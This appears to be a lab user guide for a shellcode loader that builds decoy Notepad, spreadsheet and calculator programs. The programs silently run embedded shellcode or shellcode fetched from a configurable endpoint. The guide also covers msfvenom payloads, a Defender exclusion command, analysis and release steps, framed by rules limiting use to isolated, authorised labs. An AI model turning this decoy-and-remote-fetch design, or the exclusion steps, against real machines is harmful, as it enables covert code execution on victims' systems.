# User guide

How to build NorthDetect Loader, how to test it safely in an isolated lab, how to analyse what you built, and how to clean up afterwards. The guide is written for someone who has not worked with loaders before.

- [Rules before you start](#rules-before-you-start)
- [1. Prepare the build machine](#1-prepare-the-build-machine)
- [2. Build a program](#2-build-a-program)
- [3. Check what you built](#3-check-what-you-built)
- [4. Prepare the lab machine](#4-prepare-the-lab-machine)
- [5. Run and observe](#5-run-and-observe)
- [6. Static analysis](#6-static-analysis)
- [7. Dynamic analysis](#7-dynamic-analysis)
- [8. Clean up](#8-clean-up)
- [9. Custom payloads](#9-custom-payloads)
- [10. Troubleshooting](#10-troubleshooting)
- [11. Release process](#11-release-process)
- [12. Import into NorthDetect Toolkit](#12-import-into-northdetect-toolkit)
- [13. Windows tests on GitHub Actions](#13-windows-tests-on-github-actions)
- [The commands in this guide](#the-commands-in-this-guide)

## Rules before you start

1. **Only your own systems, or systems with written permission.** A school's, a friend's or an employer's computer is not a lab.
2. **An isolated virtual machine.** No shared folders with the host, no access to other machines you care about. Take a snapshot before you start.
3. **Nobody runs a program without agreeing to it.** Do not send the file to anyone. Not by e-mail, not in a chat.
4. **No evasion.** Do not try to get the program past antivirus. Use the lab exception described below, in the lab machine only.
5. **Only payloads you generated yourself and understand.** The demo payload opens Calculator, and that is enough for every exercise here.

## 1. Prepare the build machine

Build on Linux (Debian, Ubuntu or Kali). The tools come from the package manager. The builder and the reference endpoint need no Python package beyond the standard library and Tk.

```bash
sudo apt install gcc-mingw-w64-x86-64 python3-tk
python3 --version                    # needs 3.11 or newer; verified with 3.14.10
x86_64-w64-mingw32-gcc --version     # verified with GCC 16
python3 -m pytest --version          # to run the tests; verified with pytest 9.1.1
```

Get the project and run its tests before you build anything:

```bash
git clone https://github.com/jennie-cyber/northdetect-loader.git northdetect-loader
cd northdetect-loader
python3 -m pytest -q
```

Expected on Linux: `76 passed, 3 skipped` (measured on 2026-12-16). The three skipped are the interface tests: they run on Windows. On Windows all 79 are meant to run. The selection without payload (`-m "not payload"`) has 69 tests: the 66 that pass on Linux and the three interface tests; the ten tests with the marker `payload` are deselected. On Linux `66 passed, 3 skipped, 10 deselected` was measured on 2026-12-16, and on a GitHub Windows runner `69 passed, 10 deselected` in [run 49767184399](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49767184399) the same day.

## 2. Build a program

**With the window.** Start `python3 build_loader.py` without arguments.

| Field | What to choose |
| --- | --- |
| Programtyp (skalet) | `Anteckningar`, `Kalkylark (Office-liknande)` or `Kalkylator` |
| Filnamn | Ends in `.exe`, 1 to 40 characters, letters, digits, space, `-` and `_` |
| Last | `Demolast (öppnar Kalkylatorn)`, or the `.bin` file you choose with the button `Välj .bin-fil…` |
| Ikon (valfritt) | A `.ico` file of your own |

Click **Bygg…**, choose where to save, and wait for `Klar:` in the status line. The build runs in the background, so the window keeps responding. On the command line the same result is printed as `[ OK  ] Built <path>`, followed by the file's size and SHA-256.

**On the command line:**

```bash
python3 build_loader.py --skin notes --out dist/Anteckningar.exe
python3 build_loader.py --skin sheet --out dist/Kalkylark.exe
python3 build_loader.py --skin calc --out dist/Kalkylator.exe
python3 build_loader.py --skin notes --icon ikon.ico --out dist/Program.exe
python3 build_loader.py --skin notes --payload last.bin --icon ikon.ico --out dist/Program.exe
python3 build_loader.py --skin notes --endpoint http://127.0.0.1:8000/payload --out dist/Egen.exe
python3 build_loader.py --version
```

Every command prints the banner first. The texts are English by default and Swedish with `--lang sv`; `python3 build_loader.py --lang sv --help` shows the help menu in Swedish.

Without `--out`, the file lands in the current folder under the skin's standard name.

**Reference version without payload.** To look at the interface without any payload, for example to test it, build the reference version. It is the same window without shellcode:

```bash
python3 build_loader.py --skin notes --reference     # Anteckningar-reference.exe in the current folder
python3 build_loader.py --skin sheet --reference     # Kalkylark-reference.exe in the current folder
python3 build_loader.py --skin calc --reference      # Kalkylator-reference.exe in the current folder
python3 make_release.py --reference                  # reference package with the three programs and ui_probe.exe
```

Start with this one when you follow the guide for the first time. The interface test for the calculator is started in the reference package with `ui_probe.exe Kalkylator-reference.exe calc`; the other skins take `notes` and `sheet`. The checklist for Windows is in [test-matrix.md](test-matrix.md#windows-checklist).

**From a REST endpoint, on the command line only.** `--endpoint URL` builds a program that asks the endpoint first and holds the demo payload as a fallback. **Every time the program starts, it reads the address from `endpoint.txt` next to itself and asks the endpoint.** With an endpoint answering, the payload comes from the endpoint; without one, from the file. Either way Windows' Calculator opens, shortly after the program's own calculator window. **In the lab, start the endpoint first, then the program:** the assignment is about the endpoint, and the only sign that the payload came from it is the line `[INFO ] <client address> GET /payload 200` in the endpoint's own window. The address of `--endpoint` is the fallback for when `endpoint.txt` is missing or invalid. The lab's reference endpoint is `endpoint_server.py`, on Python's standard library only. On one machine, Python 3 on it:

```bash
python3 endpoint_server.py --port 8765            # let it run
python3 build_loader.py --skin calc --endpoint http://127.0.0.1:8765/payload --out dist/Kalkylator.exe
dist/Kalkylator.exe                   # in the lab machine, with endpoint.txt next to it
```

**`endpoint.txt`** lies in the program's own folder. It holds one line, the address: in the package `http://127.0.0.1:8000/payload`. Valid is an `http://` or `https://` address of ASCII characters, at most 2047 characters; a UTF-8 byte order mark, and spaces and line breaks around the address, are allowed. Anything else, or no file: the program uses the address from the build. So any endpoint can be used without a new build; change the line in `endpoint.txt`.

**An endpoint on another machine:** start it there with `python3 endpoint_server.py --host <that machine's address>`, and put `http://<that address>:8000/payload` in `endpoint.txt`. Only `127.0.0.1` was tested.

The builder checks the address before anything is built (`http://` or `https://`, a host, a port that is a number, ASCII only, no whitespace, quotation marks or backslashes, at most 2048 characters; not together with `--payload` or `--reference`), prints an `[INFO ]` line that names the address as the fallback, then builds as usual. After the banner it prints `[INFO ] Fallback endpoint, used by the program when endpoint.txt next to it is missing or invalid: <address>`. While the program runs, the endpoint prints `[INFO ] <client address> GET /payload 200`, one line per start of the program. That line is on the [Windows checklist](test-matrix.md#windows-checklist), and it is the only sign that the payload came from the endpoint: the program says nothing about which of the two ran.

The endpoint must answer with HTTP status 200 and a JSON document `{"payload": "<shellcode in base64>"}`; the first key `payload` of the document is used, whitespace in the base64 is skipped and padding may be absent. `GET /` of the reference endpoint tells the size and the SHA-256 of the payload, and another path gives status 404.

**When the endpoint fails** (no answer within the timeouts, another status, no JSON, no field, not base64, empty), the program says nothing and runs the demo payload in the file instead. When nothing listens on the address the connection is refused at once, so the fallback is expected at once; when the address points at a machine that does not answer, it comes after the timeouts (5 s for the name, 5 for the connection, 10 for the request, 10 for the answer). Not measured. A certificate the machine does not trust also fails; there is no option that ignores certificate errors. **An endpoint of your own is a payload of your own:** nothing checks what the endpoint answers, at any start, so the rules of [Custom payloads](#9-custom-payloads) hold. The request carries the User-Agent `NorthDetect Loader/0.2.0` and nothing of the computer. The builder's window has no field for an endpoint.

**Not verified:** the endpoint program `Kalkylator.exe` has not been run on Windows, with an endpoint answering or without one, and the fallback has never run anywhere; it follows from the source code. Reading `endpoint.txt` has not run on Windows either. In the owner's two tests on 2026-12-15, with the earlier build that had no fallback, the window opened and Calculator did not; the second time the endpoint was not running. The owner tests it in the lab VM.

## 3. Check what you built

```bash
ls -l dist/
sha256sum dist/Anteckningar.exe
x86_64-w64-mingw32-objdump -p dist/Anteckningar.exe | sed -n '/Subsystem/p'
```

Expected for the two standard programs: 69 120 and 72 192 bytes, and `Subsystem 2 (Windows GUI)`. A different compiler version can give other sizes. A program built with `--endpoint` (`Kalkylator.exe`: 107 520 bytes) holds the demo payload once, like the demonstration programs: the search for `calc.exe` under [Static analysis](#6-static-analysis) finds it, and `x86_64-w64-mingw32-objdump -p` shows `WINHTTP.dll` in the import table.

**Build the release package** (the calculator `Kalkylator.exe` with `endpoint.txt`, plus `Readme.txt` and `SHA256SUMS`; the demonstration programs are no longer in it):

```bash
python3 make_release.py
unzip -l dist/northdetect-loader-0.2.0-win64.zip
```

Keep the SHA-256 values you compute here. You will compare them with the files on the lab machine.

## 4. Prepare the lab machine

1. Make sure the machine is isolated, and take a snapshot.
2. Create a folder for the test, for example `C:\labb`. Nothing else belongs in it.
3.    Copy the program into the folder, for example with `scp` from a PowerShell window in the machine. The demonstration programs can also be built as above. The ZIP under **Code → Download ZIP** holds four files in the folder `windows`: the endpoint program `Kalkylator.exe`, a calculator, with `endpoint.txt`, `Readme.txt` and `SHA256SUMS`. Replace `user` and `kali-host` with the user name and address of your build machine:
   ```powershell
   scp user@kali-host:northdetect-loader/dist/Anteckningar.exe C:\labb\Anteckningar.exe
   ```
4. Check that the copy is complete. The value must equal the one from step 3 on the build machine:
   ```powershell
   Get-FileHash C:\labb\Anteckningar.exe -Algorithm SHA256
   ```
5. Defender removes the file when it finds it, so add the folder to its exclusions. This is the smallest change that makes the test possible; it leaves the rest of the machine protected. In PowerShell as administrator:
   ```powershell
   Add-MpPreference -ExclusionPath C:\labb
   ```

## 5. Run and observe

Open `C:\labb` in Explorer and double-click the program. Do it as an ordinary user, not as administrator.

Expected result:

- the window opens with a menu bar, an icon and a status bar: a text field, a table with a formula bar, or the calculator's display and twenty keys;
- Calculator opens shortly after the demonstration programs. The endpoint program opens its own calculator window and Windows' Calculator every time: with an endpoint answering, the payload comes from the endpoint; without one, from the file;
- the window stays open until you close it. If it closes by itself directly after Calculator opens, the change to the demo payload described in [architecture.md](architecture.md#the-demo-payload) does not have the intended effect. Write it down;
- the menu commands do what they say, the shortcuts work, and the status bar follows the caret or the selected row.

**The endpoint program, `Kalkylator.exe`,** is tested with two steps: first start the reference endpoint (`python3 endpoint_server.py`), then the program, with `endpoint.txt` next to it (see [2. Build a program](#2-build-a-program)). Its own calculator window opens at once: type `7 + 8 =` and the display shows `15`, and **Redigera → Kopiera resultat** puts `15` on the clipboard. Windows' Calculator opens every time: with the endpoint answering, the payload comes from the endpoint; without one, the demo payload in the file runs. The program works without the endpoint, but the assignment is about the fetch, so start the endpoint and look for its line: the endpoint's window prints `[INFO ] <client address> GET /payload 200` at each start of the program, and nothing else shows which payload ran; write it down. The checklist is in [test-matrix.md](test-matrix.md#windows-checklist).

Type in the window, select rows of the table, and try every menu command and every shortcut. That is the decoy: a program that works.

Write down what you see: window title, what works, what looks wrong. **On 2026-12-15 the owner started both demonstration programs of version 0.2.0 on a Windows machine, and both opened Calculator. Nothing else of that run was written down: your notes are the evidence for the rest.**

## 6. Static analysis

Static analysis reads the file without running it. Everything here works in the lab machine, before or after the exclusion.

```powershell
# Size, and whether the file is signed
(Get-Item C:\labb\Anteckningar.exe).Length
Get-AuthenticodeSignature C:\labb\Anteckningar.exe | Format-List Status

# The first 16 bytes, and the payload's command text
$b = [IO.File]::ReadAllBytes('C:\labb\Anteckningar.exe')
($b[0..15] | ForEach-Object { $_.ToString('X2') }) -join ' '
[Text.Encoding]::ASCII.GetString($b).IndexOf('C:\Windows\System32\calc.exe')
```

Expected:

- `69120` and `NotSigned`.
- The first bytes start with `4D 5A`: `MZ`, the start of every Windows program.
- A number around `12075`: the position of the command text in the file. `-1` would mean the text is not there.

The payload itself starts at offset `0x2e20` (`11808`) in `Anteckningar.exe` and at `0x3220` (`12832`) in `Kalkylark.exe`:

```powershell
($b[11808..11823] | ForEach-Object { $_.ToString('X2') }) -join ' '
```

Expected: `FC 48 83 E4 F0 E8 C0 00 00 00 41 51 41 50 52 51`, the same bytes as the first line of `src/payload_demo.h`. **These are the bytes Defender recognises.**

Let Defender look, without removing the file:

```powershell
$mp = "$env:ProgramFiles\Windows Defender\MpCmdRun.exe"
& $mp -Scan -ScanType 3 -File C:\labb\Anteckningar.exe -DisableRemediation
$LASTEXITCODE
```

Expected: `found 1 threats` and the name `Trojan:Win64/Meterpreter.E`, exit code 2. For these two programs that is an expectation, not a recorded observation; see [detection-analysis.md](detection-analysis.md).

On the build machine the same questions are answered with `objdump`:

```bash
x86_64-w64-mingw32-objdump -h dist/Anteckningar.exe    # sections
x86_64-w64-mingw32-objdump -p dist/Anteckningar.exe    # headers, import table
strings -n 8 dist/Anteckningar.exe | grep -i calc      # readable text
```

## 7. Dynamic analysis

Dynamic analysis looks at the program while it runs. Do this after the exclusion is in place.

**Processes.** Open Task Manager on the Details tab (or Process Explorer) while the program runs. Expected: the program, and `Calculator` or `calc.exe` started by it. In Process Explorer the child's parent is the program.

**Process creation events.** In PowerShell as administrator, before you start the program:

```powershell
Register-CimIndicationEvent -Query "SELECT * FROM Win32_ProcessStartTrace" -SourceIdentifier ps
```

Start the program, wait two seconds, then:

```powershell
Get-Event -SourceIdentifier ps | ForEach-Object { $_.SourceEventArgs.NewEvent } |
  Format-Table ProcessName, ProcessID, ParentProcessID
Unregister-Event -SourceIdentifier ps
```

Expected: one row for the program and one for `calc.exe` (on Windows 10 and 11 probably also the Calculator app process), with the program's `ProcessID` as `ParentProcessID`.

**Memory and threads.** In Process Explorer, open the program's properties. The **Threads** tab lists the threads and their start addresses; the **Memory** tab lists the memory regions. The payload thread has finished by the time you look. What remains is one private region of 4 096 bytes with the protection `RX` (read and execute) and no file behind it.

**Defender's view.** `Get-MpThreat` lists the threats Defender has registered. With the folder excluded, the program is not reported.

None of these dynamic points has been measured in this project's lab. They follow from the code. If a result differs, the observation wins: write it down.

## 8. Clean up

In the lab machine, in PowerShell as administrator:

```powershell
Remove-MpPreference -ExclusionPath C:\labb
Remove-Item C:\labb -Recurse
(Get-MpPreference).ExclusionPath
```

Expected: the last command prints nothing for `C:\labb`. Delete the downloaded ZIP and its unpacked files, log out of GitHub in the lab machine if you logged in there, and restore the snapshot if you want the machine as it was.

On the build machine, remove what you do not want to keep:

```bash
rm -rf dist/ .pytest_cache/ __pycache__/ tests/__pycache__/
```

## 9. Custom payloads

The builder accepts any raw `.bin` file as payload and embeds its bytes unchanged. Before you use that, know this:

- The payload must be **x64 shellcode in raw format** (`msfvenom -f raw`), not a DLL or an EXE.
- The payload must **end its own thread** (`EXITFUNC=thread` in Metasploit). A payload that ends the process closes the window as soon as it is done.
- The payload must **not expect command-line arguments or a socket**. It is called like a function with no arguments, in a program that opens no connection (the endpoint program opens one, to the endpoint, before it calls the payload).
- **Nothing checks the payload.** A file with private content ends up inside the program byte for byte.
- **A payload from an endpoint** (`--endpoint`) follows the same rules. The program fetches it when it starts, so the endpoint decides what runs: run it yourself, on the lab machine.

**The lab exception in Defender does not make a payload safe.** It only stops Defender from complaining about it.

## 10. Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Hittar inte MinGW-w64` | `gcc` or `windres` not on `PATH` | Install `gcc-mingw-w64-x86-64`, or on Windows add the `bin` folder of w64devkit or MSYS2 to `PATH` |
| `[FEL  ] fönstret kunde inte öppnas` | Tkinter missing, or no display | Install `python3-tk`, or use the command line |
| `Filnamnet måste sluta med .exe...` | File name has other characters, no `.exe`, or is a device name | Use letters, digits, space, `-`, `_` and `.exe` |
| `Lastfilen finns inte`, `Ikonfilen finns inte` | Wrong path | Give the path as it is on your system |
| `Kompileringen misslyckades:` followed by compiler text | The compiler or the resource compiler reported an error. An invalid `.ico` file is one cause | Read the last lines of the message; use a real `.ico` file |
| `[FAIL ] Endpointen måste vara en http://- eller https://-adress` | The address of `--endpoint` does not start with `http://` or `https://` | Give a full address, for example `http://127.0.0.1:8000/payload` |
| `[FAIL ]` with `port är felaktig` or with `högst 2048 tecken` at `--endpoint` | The port is not a number, or the address has characters other than ASCII without whitespace, quotation marks and backslashes, or is longer than 2048 characters | Correct the address; nothing is built |
| `Kalkylator.exe` opens its calculator window and Windows' Calculator, but the endpoint prints no line at all | The endpoint does not run or is not reached; the payload came from the file | Start `python3 endpoint_server.py` first, on the same machine or with `--host <address>` on another machine, then start the program again. The program says nothing on purpose |
| `Kalkylator.exe` opens both windows, the endpoint runs, but it prints no `GET /payload` line | The program asks another address than the one the endpoint serves: no `endpoint.txt` next to the program (then the address from the build is used), or `endpoint.txt` holds anything else than one address. The payload came from the file | Put one address on the first line of `endpoint.txt`, next to the program. No new build |
| The endpoint's line does not end in `200`, or the endpoint is one of your own that answers without the field `payload` in base64 | The endpoint answered, but not as the program needs; the payload came from the file. Calculator opens either way, so this is seen only in what the endpoint answers | Check what the endpoint answers. The program says nothing on purpose |
| The file disappears from the lab machine | Defender removed it | Restore it after the exclusion of step 4 is in place |
| Tests print `s` instead of `.` | Compiler missing | The build tests are skipped without MinGW-w64 |

## 11. Release process

Only the project owner publishes. Every step that leaves the machine needs the owner's approval first.

1. **Version.** Set `__version__` in `build_loader.py` and add an entry to `CHANGELOG.md`.
2. **Tests.** `python3 -m pytest -q` must pass.
3. **Package.** `python3 make_release.py` builds the calculator as the endpoint program, `Kalkylator.exe`, and creates `dist/northdetect-loader-<version>-win64.zip` with it, `endpoint.txt`, `Readme.txt` and `SHA256SUMS`. The demonstration programs are not in the package; the builder still makes them. The name follows the version automatically.
4. **Check.** Unpack the ZIP in an empty folder and compare with `SHA256SUMS` (`sha256sum -c SHA256SUMS`).
5. **Publish, with the owner's approval:**
   ```bash
   git add . ':!education' ':!docs/MASTERPLAN.md' ':!docs/SLUTRAPPORT.md' ':!docs/MIGRATION-UBUNTU.md'
   git commit -m "NorthDetect Loader <version>"
   git push
   python3 make_release.py --reference
   gh release create v<version> dist/northdetect-loader-<version>-win64.zip dist/northdetect-loader-<version>-reference-win64.zip
   ```
6. **The folder `windows`.** Replace its four files with the files of the new normal package (`Kalkylator.exe`, `endpoint.txt`, `Readme.txt` and `SHA256SUMS`), so that the ZIP under **Code → Download ZIP** holds the current program. Check them with `sha256sum -c SHA256SUMS` in the folder (two lines `OK`), and commit them with the version.
7. **The endpoint program on GitHub.** The workflow `windows-endpoint.yml` is prepared and has not run. The owner decides whether it runs on GitHub's Windows runner; it needs the owner's explicit acceptance, because the demo payload in the program would run on the runner if the fetch failed. Until then the endpoint program is tested by hand in the lab VM.

**The name of the repository.** The repository was renamed from `decoy-loader-lab` to `northdetect-loader` on 2026-12-15, and the release `v0.2.0` was published under the new name. Another repository is renamed with:

```bash
gh repo rename <new name>
```

Then check three things: the new address opens; the old address redirects to it; and the release and the README files name the new address.

## 12. Import into NorthDetect Toolkit

NorthDetect Toolkit has its own rule for who may change the main project: its maintainer, when no other session is working in it. The catalogue entry is therefore prepared here and not applied there.

> **Status on 2026-12-08: superseded. Do not apply the four files below.** The owner decided that NorthDetect Loader belongs under **Built-in Tools** of NorthDetect Toolkit, in the category *Security Research & Lab Tools*. External Tools is for programs of other makers only. The files are kept as a record. What replaces them is prepared in the project's internal masterplan.

Four files are ready in `handover/`:

- `northdetect-external-tools.json`: the entry itself.
- `northdetect-loader.catalogue.patch`: the same entry as a change to `app/resources/external_tools/catalogue.json` in a checkout of NorthDetect Toolkit. It adds the entry at the end of the list and changes no other line.
- `northdetect-loader.toolkit-tests.patch`: what has to change in three test files of the Toolkit so that its tests describe the catalogue again.
- `toolkit-maintainer-instruction.md`: the same changes test by test, what must not change, the proposed phase and how to check the result.

The maintainer applies the first patch in the root folder of the Toolkit, after checking that nobody else is working there:

```bash
git apply --check /path/to/northdetect-loader/handover/northdetect-loader.catalogue.patch
git apply /path/to/northdetect-loader/handover/northdetect-loader.catalogue.patch
```

If the catalogue has changed since the patch was made (against commit `62abeb8`), `git apply` refuses. Then the entry is added by hand, as the last object of the `tools` list.

What a check in an isolated copy of the Toolkit (commits `432df0d`, `b2001e5` and `62abeb8`, on 2026-12-07 and 2026-12-08) showed:

1. The catalogue's validator accepts the entry without errors. The External Tools page shows it as a fifth card; search, the category filter and the platform filters find it. The entry proposes the phase **Manual testing** (`manual-testing`), so the information page shows where it fits instead of `Unknown`. It also carries four lines of a normal workflow, as the four other entries do since the Toolkit's commit of 2026-12-07.
2. Ten tests of the Toolkit do not pass until they are updated. Seven stop because the test file uses the fixed date 2026-12-06 and this entry was verified on 2026-12-08. Three compare the catalogue with the four entries that existed when they were written. Once the date is corrected, four assertions in the same file need the new entry too. The tests belong to the Toolkit and must be adapted there.
3. The instruction for that is ready: `handover/toolkit-maintainer-instruction.md`. It lists test by test what each one asserts today and which change keeps the assertion true, what must not be changed, the proposed phase with its alternatives, and how to check the result. The same changes to three test files are ready as a patch, `handover/northdetect-loader.toolkit-tests.patch`. Checked in an isolated copy of the Toolkit: with both patches the five test files give 164 passed again, and nine wrong states of the entry or the catalogue are still caught.

What must not be done to make the tests green: removing an assertion, giving the entry a complement it does not have, giving it a phase that does not fit, backdating it, setting it to `unverified`, or weakening the validator's rule for dates. An expectation may change when the truth it describes has changed, never only to make a result green.

The addresses in the entry name the planned repository, `northdetect-loader`. Verify them after the rename and before the entry is committed.

## 13. Windows tests on GitHub Actions

The workflow `.github/workflows/windows-reference.yml` runs on a Windows runner at GitHub what cannot run on Linux. It ran ten times on 2026-12-15 and twice on 2026-12-16. The run that counts is the last one: [run 49767184399](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49767184399) on 2026-12-16, every step green, `69 passed, 10 deselected`, the reference package's four checksums matched, and the interface test passed for the three reference programs with 24, 21 and 30 checks, 0 failed. The run before it, 49766956086, was cancelled: it had started on the previous commit before the push. The last run of 2026-12-15, with the calculator, was [run 49644721745](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49644721745), `70 passed, 9 deselected`. The ninth run, [run 49643708224](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49643708224), failed one test: the interface test read the display through a buffer in the other process, and the key grid ended two pixels above the bottom margin. Both are fixed. The seventh run, [run 49618635680](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49618635680), was the first after the fetch of the payload moved into the program, `52 passed, 8 deselected`. The fifth run of the day failed one test of `--endpoint` (the test counted the endpoint's log line before it was written; the endpoint now logs before it answers), and the sixth was cancelled because it had started on the previous commit. The two first runs failed in the interface test's own way of reading the other program: `SetWindowText` and `EM_GETSEL`, sent from another process, did not work on the notepad's rich edit control on Windows Server 2025. That was corrected in `tests/ui_probe.c`, which now gives the text as `WM_CHAR` and reads the selection through the status bar. The results are in [test-results.md](test-results.md), section 0.9. The workflow builds and starts nothing that contains a payload, and it changes nothing in Defender. It runs the tests that build nothing with a payload; the ten tests with the marker `payload` are deselected, the endpoint program of the package included, because it holds the demo payload.

A second workflow, `.github/workflows/windows-endpoint.yml`, would build an endpoint program on the runner, let the reference endpoint answer it with two harmless test payloads, and check that the fetched bytes run as code and that the window passes the interface test. It is prepared and has not run: it needs the owner's explicit acceptance, because the demo payload in the program would run on the runner if the fetch failed.

Starting it:

1. Open the repository on GitHub and choose **Actions**.
2. Choose **Windows reference tests** on the left and press **Run workflow**.
3. Open the run when it has finished. Every step is green or red. **Tests without payload** lists the 69 tests with their output, **Interface test** shows every line of `ui_probe.exe`, and **Save the logs** holds the three probe logs as a download.

Reading the result:

| Step | A good result |
| --- | --- |
| Find the compiler, Show the tools | The versions of `gcc`, `windres` and Python are printed |
| Tests without payload | `69 passed`, when everything works |
| Reference package with checksums | Four lines that end with `OK` |
| Interface test | Three `SUMMARY` lines with `failed=0`: `passed=24`, `passed=21` and `passed=30` |
| Defender, read only | `AMRunningMode` and the list of threats, for information only |

A line with `SKIP` in the interface test means that the runner's session could not do that check. Ctrl+A and Ctrl+N through the keyboard need an interactive desktop, and the spreadsheet's copy of a row needs a clipboard. GitHub's Windows runners do not guarantee either. Those checks then stay on the [Windows checklist](test-matrix.md#windows-checklist), together with the display scale above 100 percent and the look of the windows, which the workflow cannot check at all.

What was verified about the workflow before its first run, and what the runs of 2026-12-15 showed, is in [test-matrix.md](test-matrix.md#github-actions-workflow).

## The commands in this guide

| Command | What it is | Used for |
| --- | --- | --- |
| `python3 build_loader.py` | The builder | Start the window |
| `python3 make_release.py` | The packaging script | Build the ZIP |
| `python3 endpoint_server.py` | The reference endpoint | Serve a payload as JSON; the endpoint program asks it when it starts |
| `python -m pytest -m "not payload"` | The tests, narrowed | Run only the tests without the marker `payload` |
| `sha256sum`, `Get-FileHash` | Hash tools on Linux and Windows | Check that a file is unchanged |
| `x86_64-w64-mingw32-objdump` | Part of MinGW-w64 | Read headers, sections and imports of a Windows program |
| `strings` | Part of binutils | Show readable text in a file |
| `Add-MpPreference -ExclusionPath` | Defender command | Exclude the lab folder |
| `Remove-MpPreference -ExclusionPath` | Defender command | Remove the exclusion again |
| `Get-MpComputerStatus`, `Get-MpThreat` | Defender commands | Status and registered threats |
| `MpCmdRun.exe -Scan ... -DisableRemediation` | Defender's command line tool | Scan one file and leave it in place |
| `Get-AuthenticodeSignature` | PowerShell command | Is the file signed? |
| `[IO.File]::ReadAllBytes` | .NET through PowerShell | The whole file as bytes |
| `Register-CimIndicationEvent` | WMI event subscription | One event per started process |
| `$LASTEXITCODE` | Automatic variable | Exit code of the last external program |
